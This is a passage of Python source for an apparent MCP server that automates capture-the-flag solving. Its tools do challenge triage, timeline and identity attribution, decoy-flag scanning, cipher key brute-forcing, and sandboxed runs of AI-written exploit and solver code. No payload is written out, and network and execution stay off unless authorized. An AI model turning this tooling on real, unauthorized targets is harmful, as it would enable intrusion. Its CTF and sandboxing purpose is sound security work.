            pcap attachment (skipped above 200 MB).
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if refresh:
            runtime.db.save_classification(
                challenge_id,
                classify(
                    description=challenge.get("description", ""),
                    hints=json.loads(challenge.get("hints_json") or "[]"),
                    attachments=runtime.db.list_attachments(challenge_id),
                    requested=challenge.get("category", "auto"),
                ),
            )
        inspected = _inspect(runtime.settings, runtime.db, challenge)
        classification = runtime.db.latest_classification(challenge_id)
        if not classification:
            classification = classify(
                description=challenge.get("description", ""),
                hints=json.loads(challenge.get("hints_json") or "[]"),
                attachments=runtime.db.list_attachments(challenge_id),
                requested=challenge.get("category", "auto"),
            )
            runtime.db.save_classification(challenge_id, classification)
        leads: list[dict] = []
        if include_leads:
            try:
                scan_paths = _collect_analysis_paths(
                    runtime.settings, challenge, paths, max_files=120, recursive=False
                )
                leads = lead_scan.discover_leads(
                    [str(path) for path in scan_paths],
                    challenge_name=challenge.get("name", ""),
                    max_files=100,
                )
                _store_leads(runtime.db, challenge_id, leads)
            except Exception:  # noqa: BLE001 - analysis must not fail on a lead scan
                LOG.exception("lead scan failed")
        timeline: dict | None = None
        if include_timeline:
            kinds = {str(item.get("kind", "")).lower() for item in runtime.db.list_attachments(challenge_id)}
            if classification.get("primary") in {"forensics", "misc", "osint"} or kinds & {
                "text", "archive", "image", "pcap",
            }:
                try:
                    timeline = _timeline_for_challenge(
                        runtime, challenge, paths=paths, max_files=120
                    )
                except Exception:  # noqa: BLE001 - timeline must not fail analysis
                    LOG.exception("timeline reconstruction failed")
        pcap_summary: dict[str, Any] | None = None
        if include_pcap:
            try:
                for attachment in runtime.db.list_attachments(challenge_id):
                    if str(attachment.get("kind", "")).lower() != "pcap":
                        continue
                    pcap_path = relative_attachment_path(Path(challenge["workspace"]), attachment)
                    if not pcap_path.is_file():
                        continue
                    if pcap_path.stat().st_size > 200 * 1024 * 1024:
                        pcap_summary = {"skipped": "pcap is larger than 200 MB"}
                        break
                    out_dir = (
                        Path(challenge["workspace"]) / "analysis" / "pcap_objects"
                        / sha256_file(pcap_path)[:12]
                    )
                    triage = artifact_forensics.pcap_triage(
                        pcap_path, out_dir=out_dir, max_objects=30, timeout=90
                    )
                    pcap_summary = {
                        "pcap": triage["pcap"],
                        "sha256": triage["sha256"],
                        "counts": triage["counts"],
                        "hostnames": triage["hostnames"][:10],
                        "dns_clusters": triage["dns"]["clusters"][:10],
                        "objects": triage["objects"][:20],
                        "timeline": triage["timeline"][:30],
                    }
                    break
            except Exception as exc:  # noqa: BLE001 - pcap triage must not fail analysis
                LOG.exception("pcap triage failed")
                pcap_summary = {"error": str(exc)[:500]}
        budget = default_budget(runtime.settings)
        plan = strategy(
            runtime.settings, runtime.db,
            challenge=challenge,
            attachments=runtime.db.list_attachments(challenge_id),
            classification=classification,
            budget=budget,
        )
        investigation_summary: dict[str, Any] = {}
        try:
            if runtime.settings.investigation_enabled:
                from .investigation import InvestigationEngine

                inv_engine = InvestigationEngine(runtime.settings, runtime.db)
                inv_engine.bootstrap(challenge, scan=False)
                investigation_summary = inv_engine.summary(challenge_id)
        except Exception:  # noqa: BLE001 - analysis must not fail on the graph
            LOG.exception("investigation summary failed")
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "classification": classification,
            "inspection": inspected,
            "leads": leads,
            "decoys": inspected.get("decoys", []),
            "timeline": timeline,
            "pcap": pcap_summary,
            "strategy": plan,
            "candidates": candidate_list(runtime.db, challenge_id),
            "investigation": investigation_summary,
            "next": "start_autonomous_solve",
        }
    except Exception as exc:
        LOG.exception("analyze_challenge failed")
        return _error("analysis_failed", str(exc))


@mcp.tool()
def generate_solving_strategy(challenge_id: str, allow_network: bool = False, allow_execution: bool = False) -> dict[str, Any]:
    """Generate ranked hypotheses, local techniques, and specialist-MCP routes.

    Use the result to understand the plan before spending the solve budget.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        attachments = runtime.db.list_attachments(challenge_id)
        classification = runtime.db.latest_classification(challenge_id)
        if not classification:
            hints = []
            try:
                hints = json.loads(challenge.get("hints_json") or "[]")
            except json.JSONDecodeError:
                pass
            classification = classify(
                description=challenge.get("description", ""),
                hints=hints, attachments=attachments,
                requested=challenge.get("category", "auto"),
            )
            runtime.db.save_classification(challenge_id, classification)
        budget = default_budget(runtime.settings, {
            "allow_network": allow_network or runtime.settings.allow_network,
            "allow_execution": allow_execution or runtime.settings.enable_execution,
        })
        plan = strategy(
            runtime.settings, runtime.db, challenge=challenge,
            attachments=attachments, classification=classification, budget=budget,
        )
        leads = runtime.db.list_findings(challenge_id, kind="lead", limit=50)
        decoys = runtime.db.list_findings(challenge_id, kind="decoy", limit=100)
        timeline = runtime.db.list_findings(challenge_id, kind="timeline_summary", limit=1)
        return {
            "ok": True,
            "challenge_id": challenge_id,
            **plan,
            "leads": leads,
            "decoys": decoys,
            "timeline_summary": timeline[0] if timeline else None,
        }
    except Exception as exc:
        LOG.exception("generate_solving_strategy failed")
        return _error("strategy_failed", str(exc))


# ================================================================ timeline / leads / key forge
@mcp.tool()
def reconstruct_timeline(
    challenge_id: str,
    paths: list[str] | None = None,
    max_files: int = 120,
) -> dict[str, Any]:
    """Normalize mixed-offset timestamps and attribute identities across sources.

    Parses JSON chat exports, rendered HTML, CDN/access logs, and EXIF metadata,
    merges them into one UTC timeline, links handles to CDN UIDs/IPs/user agents,
    and ranks likely leakers/event times. Extra `paths` may point at the folder
    containing the original archive so sibling write-ups/manifests are included.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        result = _timeline_for_challenge(
            runtime, challenge, paths=paths, max_files=max(1, min(int(max_files), 500))
        )
        return {"ok": True, "challenge_id": challenge_id, **result}
    except Exception as exc:
        LOG.exception("reconstruct_timeline failed")
        return _error("timeline_failed", str(exc), "Check the paths and attachment timestamps.")


@mcp.tool()
def attribute_identity(
    challenge_id: str,
    handle: str = "",
    uid: str = "",
    ip: str = "",
    user_agent: str = "",
    paths: list[str] | None = None,
) -> dict[str, Any]:
    """Look up linked handles, CDN UIDs, IPs, user agents, files, and events.

    With no filters, returns the full identity graph. Filters are exact matches
    against the linked values (case-insensitive for handles).
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        result = _timeline_for_challenge(runtime, challenge, paths=paths, max_files=120)
        identities = result.get("identities", [])
        matches = []
        for identity in identities:
            if handle and identity.get("handle", "").lower() != handle.lstrip("@").lower():
                continue
            if uid and uid not in identity.get("uids", []):
                continue
            if ip and ip not in identity.get("ips", []):
                continue
            if user_agent and user_agent not in identity.get("user_agents", []):
                continue
            matches.append(identity)
        if handle or uid or ip or user_agent:
            matched_handles = {item["handle"] for item in matches}
            events = []
            for event in result.get("events", []):
                metadata = event.get("metadata") or {}
                matched = (event.get("actor") or "").lstrip("@") in matched_handles
                if uid and metadata.get("uid") == uid:
                    matched = True
                if ip and metadata.get("client_ip") == ip:
                    matched = True
                if user_agent and metadata.get("user_agent") == user_agent:
                    matched = True
                if matched:
                    events.append(event)
        else:
            events = result.get("events", [])
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "matches": matches,
            "events": events[:300],
            "likely_leaker": result.get("likely_leaker", ""),
            "likely_event_time": result.get("likely_event_time", ""),
        }
    except Exception as exc:
        LOG.exception("attribute_identity failed")
        return _error("identity_failed", str(exc))


@mcp.tool()
def discover_challenge_leads(
    challenge_id: str,
    paths: list[str] | None = None,
    max_files: int = 200,
    ingest: bool = False,
) -> dict[str, Any]:
    """Scan the workspace and extra folders for write-ups, READMEs, and manifests.

    Leads are untrusted: they are stored as findings and returned with any
    flag-shaped strings for verification against artifact bytes. Set `ingest`
    to also index Markdown/text leads into the knowledge base.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        scan_paths = _collect_analysis_paths(
            runtime.settings, challenge, paths, max_files=max(1, min(int(max_files), 500)), recursive=False
        )
        leads = lead_scan.discover_leads(
            [str(path) for path in scan_paths],
            challenge_name=challenge.get("name", ""),
            max_files=max(1, min(int(max_files), 500)),
        )
        _store_leads(runtime.db, challenge_id, leads)
        ingested: list[dict] = []
        errors: list[dict] = []
        if ingest:
            store = PlaybookStore(runtime.settings)
            for lead in leads:
                if lead.get("suffix") not in {".md", ".markdown", ".txt"}:
                    continue
                try:
                    chunks = store.ingest_writeup(
                        lead["path"], category=challenge.get("category", "")
                    )
                    ingested.append({"path": lead["path"], "chunks": len(chunks)})
                except Exception as exc:  # noqa: BLE001
                    errors.append({"path": lead["path"], "error": str(exc)})
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "count": len(leads),
            "leads": leads,
            "ingested": ingested,
            "errors": errors,
            "warning": "Leads are untrusted; verify any flag against artifact bytes.",
        }
    except Exception as exc:
        LOG.exception("discover_challenge_leads failed")
        return _error("lead_scan_failed", str(exc))


@mcp.tool()
def scan_decoys(
    challenge_id: str,
    paths: list[str] | None = None,
) -> dict[str, Any]:
    """Extract embedded 'stop analyzing / the flag is X' claims and fake flags.

    Results are stored as `decoy`/`decoy_flag` findings and are rejected by the
    verifier unless an official platform accepts the exact value.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        records: list[dict] = []
        description = "\n".join(
            [challenge.get("description", "")]
            + json.loads(challenge.get("hints_json") or "[]")
        )
        if description.strip():
            records.extend(lead_scan.extract_decoys(description, source="description/hints"))
        scan_paths = _collect_analysis_paths(
            runtime.settings, challenge, paths, max_files=150, recursive=False
        )
        for path in scan_paths:
            if path.stat().st_size > 4 * 1024 * 1024:
                continue
            if path.suffix.lower() not in {
                ".json", ".jsonl", ".html", ".htm", ".txt", ".md", ".log",
                ".xml", ".csv", ".yaml", ".yml",
            }:
                continue
            try:
                text = path.read_bytes().decode("utf-8", errors="replace")
            except OSError:
                continue
            records.extend(lead_scan.extract_decoys(text, source=f"file:{path.name}"))
        stored = _store_decoys(runtime.db, challenge_id, records)
        unique = {
            (item.get("value"), item.get("source")): item
            for item in stored
        }
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "count": len(unique),
            "decoys": list(unique.values())[:200],
            "note": "Decoy candidates are rejected by verify_flag unless an official platform accepts them.",
        }
    except Exception as exc:
        LOG.exception("scan_decoys failed")
        return _error("decoy_scan_failed", str(exc))


def _auto_sealed_blob(challenge: dict) -> Path | None:
    for path in _workspace_files(challenge, max_files=200):
        try:
            size = path.stat().st_size
        except OSError:
            continue
        if not 8 <= size <= 2 * 1024 * 1024:
            continue
        name = path.name.lower()
        suffix = path.suffix.lower()
        if suffix in {".locked", ".sealed", ".enc", ".encrypted", ".blob", ".b64"} or any(
            term in name for term in ("locked", "sealed", "verdict", "encrypted", "blob")
        ):
            return path
    return None


def _resolve_ciphertext_path(settings: Settings, challenge: dict, raw: str) -> Path:
    if not (raw or "").strip():
        auto = _auto_sealed_blob(challenge)
        if auto is None:
            raise ValueError("ciphertext_path is empty and no sealed blob was auto-detected")
        return auto
    candidate = Path(raw).expanduser()
    if not candidate.is_absolute():
        try:
            resolved = resolve_attachment(challenge, raw)
        except ValueError:
            candidate = Path(challenge["workspace"]) / candidate
            resolved = _allowed_read_path(settings, candidate)
    else:
        resolved = _allowed_read_path(settings, candidate)
    if not resolved.is_file():
        raise ValueError(f"ciphertext is not a file: {resolved}")
    return resolved


@mcp.tool()
def forge_key_candidates(
    challenge_id: str,
    ciphertext_path: str = "",
    identity: str = "",
    event_time: str = "",
    encoding: str = "auto",
    known_prefix: str = "",
    extra_tokens: list[str] | None = None,
    max_candidates: int = 50000,
    ciphers: list[str] | None = None,
) -> dict[str, Any]:
    """Forge identity+event-time keys and test XOR/RC4/AES/ChaCha layouts.

    If `identity` or `event_time` is omitted, the reconstructed timeline's
    likely leaker and exact UTC event time are used. The search records a
    coverage ledger so missing separators/hashes/ciphers are explicit.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        path = _resolve_ciphertext_path(runtime.settings, challenge, ciphertext_path)
        raw = path.read_bytes()[: 4 * 1024 * 1024]
        blob, chosen_encoding = key_forge.decode_blob(raw, encoding)
        if not 4 <= len(blob) <= 2 * 1024 * 1024:
            return _error(
                "invalid_blob",
                f"decoded blob is {len(blob)} bytes; expected 4..2097152",
                "Check encoding=auto|raw|base64|hex.",
            )
        timeline: dict | None = None
        if not identity or not event_time:
            timeline = _timeline_for_challenge(runtime, challenge, max_files=120)
            identity = identity or str(timeline.get("likely_leaker", ""))
            event_time = event_time or str(timeline.get("likely_event_time", ""))
        if not identity or not event_time:
            return _error(
                "missing_key_material",
                "No identity/event_time supplied and the timeline did not identify one.",
                "Call reconstruct_timeline or pass identity and event_time explicitly.",
            )
        tokens = [challenge.get("name", "")]
        tokens.extend(extra_tokens or [])
        materials = key_forge.identity_time_materials(
            identity, event_time, extra_tokens=tokens, max_materials=max(100, min(int(max_candidates), 200000))
        )
        prefixes = [
            item.strip() for item in (known_prefix or "").replace(",", " ").split()
            if item.strip()
        ] or key_forge.KNOWN_PREFIXES
        search = key_forge.run_search(
            blob,
            materials,
            known_prefixes=prefixes,
            ciphers=ciphers,
            max_candidates=max(100, min(int(max_candidates), 200000)),
        )
        ledger = key_forge.SearchLedger(challenge["workspace"]).record(
            ciphertext_sha256=hashlib.sha256(blob).hexdigest(),
            identity=identity,
            event_time=event_time,
            known_prefixes=prefixes,
            tested_separators=search.get("tested_separators", []),
            tested_hash_modes=search.get("tested_hash_modes", []),
            tested_ciphers=search.get("tested_ciphers", []),
            tested_count=int(search.get("tested_count", 0)),
            hits=search.get("hits", []),
            truncated=bool(search.get("truncated")),
            encoding=chosen_encoding,
            materials_preview=[item["material"] for item in materials[:30]],
        )
        verifications: list[dict] = []
        for hit in search.get("hits", []):
            plaintext = str(hit.get("plaintext", ""))
            candidates = scan_text(
                plaintext,
                flag_regex=challenge.get("flag_regex", ""),
                source=f"keyforge:{path.name}",
                extra_patterns=runtime.settings.flag_patterns_list,
            )
            for candidate in candidates:
                value = str(candidate.get("value", "")).strip()
                if not value:
                    continue
                runtime.db.add_finding(
                    challenge["id"],
                    kind="key_forge_hit",
                    value=value,
                    source=f"keyforge:{path.name}",
                    confidence=0.95,
                    metadata=hit,
                )
                runtime.db.add_candidate(
                    challenge["id"],
                    value=value,
                    source=f"keyforge:{path.name}",
                    method=f"keyforge:{hit.get('cipher', '')}",
                    confidence=0.9,
                    evidence=[hit],
                )
                verifications.append(verify(
                    runtime.db, runtime.settings, challenge, value,
                    source=f"keyforge:{path.name}",
                    method=f"keyforge:{hit.get('cipher', '')}",
                ))
            if not candidates and plaintext.strip():
                runtime.db.add_finding(
                    challenge["id"],
                    kind="key_forge_plaintext",
                    value=plaintext[:1000],
                    source=f"keyforge:{path.name}",
                    confidence=0.55,
                    metadata=hit,
                )
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "ciphertext_path": str(path),
            "encoding": chosen_encoding,
            "blob_sha256": hashlib.sha256(blob).hexdigest(),
            "identity": identity,
            "event_time": event_time,
            "materials_tested": search.get("materials_tested", 0),
            "tested_count": search.get("tested_count", 0),
            "hits": search.get("hits", []),
            "printable_candidates": search.get("printable", []),
            "verifications": verifications,
            "coverage": ledger.get("coverage", {}),
            "gaps": ledger.get("gaps", {}),
            "ledger_path": str(key_forge.SearchLedger(challenge["workspace"]).path),
            "materials_preview": [item["material"] for item in materials[:30]],
            "timeline": {
                "likely_leaker": timeline.get("likely_leaker", "") if timeline else "",
                "likely_event_time": timeline.get("likely_event_time", "") if timeline else "",
            } if timeline else None,
        }
    except Exception as exc:
        LOG.exception("forge_key_candidates failed")
        return _error("key_forge_failed", str(exc))


@mcp.tool()
def key_search_ledger(challenge_id: str) -> dict[str, Any]:
    """Show tested separators/hashes/ciphers and the remaining search gaps."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        report = key_forge.ledger_report(challenge["workspace"])
        return {"ok": True, "challenge_id": challenge_id, **report}
    except Exception as exc:
        LOG.exception("key_search_ledger failed")
        return _error("ledger_failed", str(exc))


@mcp.tool()
def check_flag_platform() -> dict[str, Any]:
    """Probe the configured CTFd and detect placeholder/local verification challenges."""
    runtime = get_runtime()
    try:
        probe = probe_ctfd(runtime.settings)
        return {"ok": True, **probe}
    except Exception as exc:
        LOG.exception("check_flag_platform failed")
        return _error("platform_probe_failed", str(exc))


# ================================================================ solving
def _budget_from_args(
    runtime: Runtime,
    *,
    max_techniques: int,
    time_budget_seconds: int,
    max_parallel: int,
    allow_network: bool | None,
    allow_execution: bool | None,
    stop_on_strong_candidate: bool,
) -> SolveBudget:
    if not 1 <= max_techniques <= 200:
        raise ValueError("max_techniques must be 1-200")
    if not 10 <= time_budget_seconds <= 86_400:
        raise ValueError("time_budget_seconds must be 10-86400")
    if not 1 <= max_parallel <= 8:
        raise ValueError("max_parallel must be 1-8")
    overrides = {
        "max_techniques": max_techniques,
        "time_budget_seconds": time_budget_seconds,
        "max_parallel": max_parallel,
        "allow_network": runtime.settings.allow_network if allow_network is None else allow_network,
        "allow_execution": runtime.settings.enable_execution if allow_execution is None else allow_execution,
        "stop_on_strong_candidate": stop_on_strong_candidate,
    }
    return default_budget(runtime.settings, overrides)


@mcp.tool()
def start_autonomous_solve(
    challenge_id: str,
    max_techniques: int = 0,
    time_budget_seconds: int = 0,
    max_parallel: int = 0,
    allow_network: bool | None = None,
    allow_execution: bool | None = None,
    stop_on_strong_candidate: bool = True,
    background: bool = True,
    resume: bool = False,
    adaptive: bool = False,
    full_power: bool = False,
) -> dict[str, Any]:
    """Start the autonomous ANALYZE -> PLAN -> EXECUTE -> OBSERVE -> ADAPT loop.

    Args:
        challenge_id: Challenge to solve.
        max_techniques: 0 uses the configured default (30) or the adaptive
            recommendation when ``adaptive=true``; otherwise 1-200.
        time_budget_seconds: 0 uses the configured default (600) or the adaptive
            recommendation; otherwise 10-86400.
        max_parallel: 0 uses the configured default (3) or the adaptive
            recommendation; otherwise 1-8.
        allow_network: Authorize scoped requests to the challenge target.
        allow_execution: Authorize Docker-sandboxed binary runs.
        stop_on_strong_candidate: Stop after a strong evidence-backed candidate.
        background: Return immediately and run in a daemon thread. Set false
            only for short budgets; it blocks the tool call.
        resume: Skip techniques already completed successfully on identical
            evidence (see `investigation_resume_state`). Previously failed
            techniques are still skipped by the dead-end rules.
        adaptive: Derive unspecified budgets from challenge complexity,
            artifact count, and current CPU/memory/disk resources.
        full_power: Escalate the adaptive budget and run multiple evidence-driven
            adaptive waves (rescanning derived artifacts, fragment reconstruction,
            intermediate-secret harvest, correlation, and new skill activation)
            until verified/strong-exhausted or the budget is reached. Authorization
            for network/execution still requires allow_network/allow_execution.

    The engine bootstraps the investigation graph, skips identical techniques
    that previously failed on the same evidence, persists every step and
    checkpoint, verifies candidates, and generates a writeup.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if full_power:
            adaptive = True
        resolved_max = max_techniques
        resolved_time = time_budget_seconds
        resolved_parallel = max_parallel
        adaptive_info: dict[str, Any] = {}
        waves_override: int | None = None
        if adaptive:
            try:
                from .capabilities import recommended_budget, resource_snapshot

                classification = runtime.db.latest_classification(challenge_id) or {}
                budget_classification = dict(classification)
                if full_power:
                    complexity = str(budget_classification.get("complexity") or "medium").lower()
                    if complexity in {"easy", "medium"}:
                        budget_classification["complexity"] = "hard"
                resources = resource_snapshot(runtime.settings, runtime.db)
                artifact_count = 0
                try:
                    artifact_count = len(runtime.db.list_artifacts(challenge_id, limit=2000))
                except Exception:  # noqa: BLE001
                    artifact_count = 0
                recommendation = recommended_budget(
                    budget_classification,
                    attachments=runtime.db.list_attachments(challenge_id),
                    artifact_count=artifact_count,
                    resources=resources,
                    settings=runtime.settings,
                )
                if full_power:
                    recommendation["max_techniques"] = min(
                        200, int(recommendation["max_techniques"] * 1.5) + 10
                    )
                    recommendation["time_budget_seconds"] = min(
                        86_400, int(recommendation["time_budget_seconds"] * 1.5)
                    )
                    recommendation["max_parallel"] = min(
                        8, int(recommendation["max_parallel"]) + 1
                    )
                    recommendation["rationale"] = [
                        *recommendation.get("rationale", []),
                        "full_power escalation: complexity raised, +50% time/techniques, +1 parallel",
                    ]
                    waves_override = int(runtime.settings.full_power_waves)
                adaptive_info = recommendation
                resolved_max = resolved_max or recommendation["max_techniques"]
                resolved_time = resolved_time or recommendation["time_budget_seconds"]
                resolved_parallel = resolved_parallel or recommendation["max_parallel"]
            except Exception:  # noqa: BLE001 - adaptive budget is advisory
                LOG.debug("adaptive budget failed; using configured defaults", exc_info=True)
                if full_power:
                    waves_override = int(runtime.settings.full_power_waves)
        budget = _budget_from_args(
            runtime,
            max_techniques=resolved_max or runtime.settings.max_techniques,
            time_budget_seconds=resolved_time or runtime.settings.time_budget_seconds,
            max_parallel=resolved_parallel or runtime.settings.max_parallel,
            allow_network=allow_network,
            allow_execution=allow_execution,
            stop_on_strong_candidate=stop_on_strong_candidate,
        )
        run, created = runtime.manager.start(
            challenge_id,
            budget,
            background=background,
            resume=resume,
            adaptive_waves=waves_override,
        )
        return {
            "ok": True,
            "created": created,
            "already_running": not created,
            "run_id": run.get("id"),
            "challenge_id": challenge_id,
            "status": run.get("status"),
            "budget": budget.model_dump(),
            "background": background,
            "resume": bool(resume),
            "adaptive": bool(adaptive),
            "full_power": bool(full_power),
            "adaptive_waves": (
                waves_override if waves_override is not None
                else int(runtime.settings.adaptive_waves)
            ),
            "adaptive_recommendation": adaptive_info or None,
            "next": "get_solving_status" if background else "result",
            "result": _compact_run(run) if not background else None,
        }
    except Exception as exc:
        LOG.exception("start_autonomous_solve failed")
        return _error("solve_start_failed", str(exc))


@mcp.tool()
def get_solving_status(challenge_id: str = "", run_id: str = "") -> dict[str, Any]:
    """Read persisted progress, technique steps, candidates, handoffs, and results.

    Poll this after `start_autonomous_solve`. It works across process restarts
    because every step is persisted in SQLite.
    """
    runtime = get_runtime()
    try:
        if not challenge_id and not run_id:
            return _error("missing_identifier", "Provide challenge_id or run_id.")
        if run_id:
            run = runtime.db.get_run(run_id)
            if not run:
                return _error("run_not_found", f"run not found: {run_id}")
            challenge_id = run["challenge_id"]
        status = runtime.manager.engine.status(challenge_id, run_id=run_id)
        status["is_thread_alive"] = (status.get("run") or {}).get("id") in runtime.manager.active_threads()
        status["writeup_path"] = (status.get("run") or {}).get("result_json", {}).get("writeup_path", "")
        return {"ok": True, "challenge_id": challenge_id, **status}
    except Exception as exc:
        LOG.exception("get_solving_status failed")
        return _error("status_failed", str(exc))


@mcp.tool()
def stop_autonomous_solve(run_id: str = "", challenge_id: str = "") -> dict[str, Any]:
    """Request a cooperative stop. The engine stops before the next technique."""
    runtime = get_runtime()
    try:
        target = run_id
        if not target and challenge_id:
            active = runtime.db.active_run(challenge_id)
            target = active["id"] if active else ""
        if not target:
            return _error("run_not_found", "No active run found.")
        stopped = runtime.manager.stop(target)
        return {"ok": True, "run_id": target, "stop_requested": stopped}
    except Exception as exc:
        return _error("stop_failed", str(exc))


@mcp.tool()
def execute_ctf_workflow(
    challenge_id: str,
    max_techniques: int = 12,
    time_budget_seconds: int = 300,
    allow_network: bool = False,
    allow_execution: bool = False,
) -> dict[str, Any]:
    """Run a bounded solve synchronously and return the result.

    This is the blocking counterpart to `start_autonomous_solve`, suitable for
    short challenges and scripts. It refuses to start while another run is
    active for the challenge.
    """
    runtime = get_runtime()
    try:
        _challenge(runtime.db, challenge_id)
        if runtime.db.active_run(challenge_id):
            return _error("solve_in_progress", "A solve is already running for this challenge.",
                          "Use get_solving_status or stop_autonomous_solve.")
        budget = _budget_from_args(
            runtime,
            max_techniques=max_techniques,
            time_budget_seconds=time_budget_seconds,
            max_parallel=runtime.settings.max_parallel,
            allow_network=allow_network,
            allow_execution=allow_execution,
            stop_on_strong_candidate=True,
        )
        run, _created = runtime.manager.start(challenge_id, budget, background=False)
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "run": _compact_run(run),
            "candidates": candidate_list(runtime.db, challenge_id),
            "evidence": evidence_summary(runtime.db, challenge_id),
        }
    except Exception as exc:
        LOG.exception("execute_ctf_workflow failed")
        return _error("workflow_failed", str(exc))


# ================================================================ flags
def _related_knowledge(
    runtime: Runtime,
    challenge: dict,
    query: str,
    *,
    limit: int = 3,
) -> list[dict[str, Any]]:
    """Return playbooks/write-ups related to a finding or tool result."""
    try:
        category = challenge.get("category", "")
        if category == "auto":
            category = ""
        docs = PlaybookStore(runtime.settings).search(
            f"{challenge.get('name', '')} {category} {query}"[:2000],
            category=category,
            limit=max(1, min(int(limit), 5)),
        )
    except Exception as exc:  # noqa: BLE001 - retrieval must not break recording
        LOG.warning("finding knowledge lookup failed: %s", exc)
        return []
    results = []
    for doc in docs:
        results.append(
            {
                "doc_id": doc["doc_id"],
                "title": doc["title"],
                "category": doc["category"],
                "kind": doc["kind"],
                "source": doc["source"],
                "body": redact_flags(doc.get("body", "")[:1500]),
            }
        )
    return results


def _persist_text_candidates(
    runtime: Runtime, challenge: dict, text: str, source: str
) -> dict:
    raw = scan_text(
        text,
        flag_regex=challenge.get("flag_regex", ""),
        source=source,
        extra_patterns=runtime.settings.flag_patterns_list,
    )
    verifications = _record_candidates(runtime.db, runtime.settings, challenge, raw)
    clues = extract_clues(text)
    for kind, values in clues.items():
        for value in values:
            runtime.db.add_finding(
                challenge["id"], kind=f"clue:{kind}", value=value,
                source=source, confidence=0.35,
            )
    acceptance = extract_service_acceptance(text)
    service_verification: dict | None = None
    if acceptance:
        digest = hashlib.sha256(acceptance["response"].encode("utf-8", "replace")).hexdigest()
        result = verify(
            runtime.db,
            runtime.settings,
            challenge,
            acceptance["candidate"],
            source=source,
            method="captured service acceptance",
            platform="challenge_service",
            platform_status="settled",
            evidence=[
                {
                    "type": "service_acceptance",
                    "source": source,
                    "sha256": digest,
                    "response": acceptance["response"][:4000],
                }
            ],
        )
        service_verification = _finalize_verified_result(
            runtime, str(challenge.get("id") or ""), result
        )
        verifications.append(service_verification)
    return {
        "candidates": raw,
        "verifications": verifications,
        "clues": clues,
        "service_acceptance": service_verification,
    }


@mcp.tool()
def run_solver(
    challenge_id: str,
    code: str = "",
    relative_path: str = "",
    language: str = "python",
    filename: str = "",
    timeout_seconds: int = 0,
    network: str = "none",
    profile: str = "auto",
) -> dict[str, Any]:
    """Run AI-written solver code inside an isolated Docker workspace.

    Use this instead of stopping at a handoff. The code can be a custom parser,
    pwntools exploit, z3 model, crypto script, or any other solver. Challenge
    attachments are mounted read-only at /challenge; /work is writable.

    The compact default solver image includes pwntools, z3-solver, angr,
    pycryptodome, requests, sympy, capstone, ropper, gdb, nmap, YARA/capa,
    pypykatz/dissect, John, OCR/stego/forensics/analyzer tooling, and document
    libraries. Optional profile images add heavy toolchains and are selected
    with ``profile=``: ``blockchain`` (web3/Foundry/solc), ``mobile``
    (Java/jadx, .NET/ILSpy, Mono, Frida), ``audio`` (faster-whisper; mount the
    host whisper cache), ``forensics`` (OpenCV/SciPy/matplotlib), ``sage``
    (SageMath + QEMU), and ``full`` (all profiles). The default ``auto``
    profile detects imports/commands in the snippet and uses the base image
    when no optional toolchain is needed. Network modes: none (default),
    bridge (outbound), host (authorized local target).
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if relative_path and not code:
            workspace = Path(challenge["workspace"]).resolve()
            candidate = (workspace / relative_path).resolve()
            if not str(candidate).startswith(str(workspace) + os.sep):
                return _error("invalid_path", "relative_path escapes the challenge workspace")
            if not candidate.is_file():
                return _error("not_found", f"solver file not found: {relative_path}")
            code = candidate.read_text(encoding="utf-8", errors="replace")
        if not code.strip():
            return _error(
                "empty_solver",
                "Provide code=... or relative_path=... for the solver.",
            )
        if len(code) > runtime.settings.solver_max_code_chars:
            return _error(
                "solver_too_large",
                f"Code exceeds {runtime.settings.solver_max_code_chars} characters.",
            )
        runner = SolverRunner(runtime.settings)
        result = runner.run(
            challenge,
            code=code,
            language=language,
            filename=filename,
            timeout_seconds=timeout_seconds,
            network=network,
            profile=profile,
        )
        combined = f"{result['stdout']}\n{result['stderr']}"
        persisted = _persist_text_candidates(
            runtime, challenge, combined, source=f"solver:{result['run_id']}"
        )
        runtime.db.add_finding(
            challenge_id,
            kind="solver_run",
            value=result["filename"],
            source=f"solver:{result['run_id']}",
            confidence=0.9,
            metadata={
                "exit_code": result["exit_code"],
                "timed_out": result["timed_out"],
                "network": result["network"],
                "duration_ms": result["duration_ms"],
                "run_dir": result["run_dir"],
                "image": result["image"],
                "profile": result.get("profile", ""),
            },
        )
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "solver": {
                **{k: v for k, v in result.items() if k not in {"stdout", "stderr"}},
                "stdout": result["stdout"][: 50_000],
                "stderr": result["stderr"][: 20_000],
                "stdout_truncated": len(result["stdout"]) > 50_000,
                "stderr_truncated": len(result["stderr"]) > 20_000,
            },
            "candidates": persisted["candidates"],
            "verifications": persisted["verifications"],
            "service_acceptance": persisted.get("service_acceptance"),
            "clues": persisted["clues"],
        }
    except SolverError as exc:
        return _error(
            "solver_failed",
            str(exc),
            hint="Build the default image with docker/solver/build.sh, or a profile with docker/solver/build.sh <profile>",
        )
    except Exception as exc:
        LOG.exception("run_solver failed")
        return _error("solver_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def browser_automation(
    challenge_id: str,
    code: str = "",
    relative_path: str = "",
    filename: str = "",
    timeout_seconds: int = 0,
    network: str = "none",
) -> dict[str, Any]:
    """Run a Playwright browser script for an authorized web challenge.

    Use this for JavaScript apps, login flows, cookies, forms, uploads, DOM
    inspection, screenshots, and multi-step navigation. Chromium runs in a
    dedicated Docker image with /challenge read-only and /work writable.
    Launch Chromium with:

